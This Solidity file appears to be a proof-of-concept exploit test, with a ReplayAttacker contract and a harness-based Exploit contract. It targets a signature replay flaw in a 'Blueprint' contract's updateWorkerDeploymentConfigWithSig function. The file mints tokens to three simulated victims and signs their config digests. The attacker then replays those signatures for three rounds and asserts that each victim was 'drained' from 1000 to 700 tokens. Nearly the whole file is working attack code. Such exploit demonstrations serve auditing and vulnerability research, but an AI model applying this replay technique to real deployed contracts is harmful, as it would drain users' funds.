// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprintReplay_268_L09_r1 {
    function updateWorkerDeploymentConfigWithSig(
        address tokenAddress,
        bytes32 projectId,
        bytes32 requestID,
        string calldata updatedBase64Config,
        bytes calldata signature
    ) external;
}

contract ReplayAttacker_268_L09_r1 {
    function attack(
        address target,
        address token,
        bytes32[] calldata projectIds,
        bytes32[] calldata requestIds,
        string[] calldata configs,
        bytes[] calldata sigs,
        uint256 rounds
    ) external {
        for (uint256 r = 0; r < rounds; r++) {
            for (uint256 i = 0; i < projectIds.length; i++) {
                IBlueprintReplay_268_L09_r1(target).updateWorkerDeploymentConfigWithSig(
                    token, projectIds[i], requestIds[i], configs[i], sigs[i]
                );
            }
        }
    }
}

contract Exploit_268_L09_r1 is ExhibitHarness {
    address[] private victims;
    bytes32[] private pids;
    bytes32[] private reqs;
    string[] private configs;
    bytes[] private sigs;

    function _addVictim(uint256 pk, bytes32 pid, string memory config) internal {
        address victim = vm.addr(pk);
        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        bytes32 req = blueprint.createAgentWithToken(
            pid, "proposal", workerAddress, "server", address(mockToken)
        );

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, config, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);

        victims.push(victim);
        pids.push(pid);
        reqs.push(req);
        configs.push(config);
        sigs.push(abi.encodePacked(r, s, v));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        _addVictim(0xA11CE, keccak256("alice"), "configA");
        _addVictim(0xB0B, keccak256("carol"), "configC");
        _addVictim(0xCAFE, keccak256("dave"), "configD");

        for (uint256 i = 0; i < victims.length; i++) {
            _victim(victims[i]);
        }

        ReplayAttacker_268_L09_r1 attacker = new ReplayAttacker_268_L09_r1();
        _attacker(address(attacker));
        _protocol(address(blueprint));

        attacker.attack(
            address(blueprint),
            address(mockToken),
            pids,
            reqs,
            configs,
            sigs,
            3
        );

        for (uint256 i = 0; i < victims.length; i++) {
            assertEq(
                mockToken.balanceOf(victims[i]),
                700e18,
                "victim was not drained by signature replay"
            );
        }
    }
}
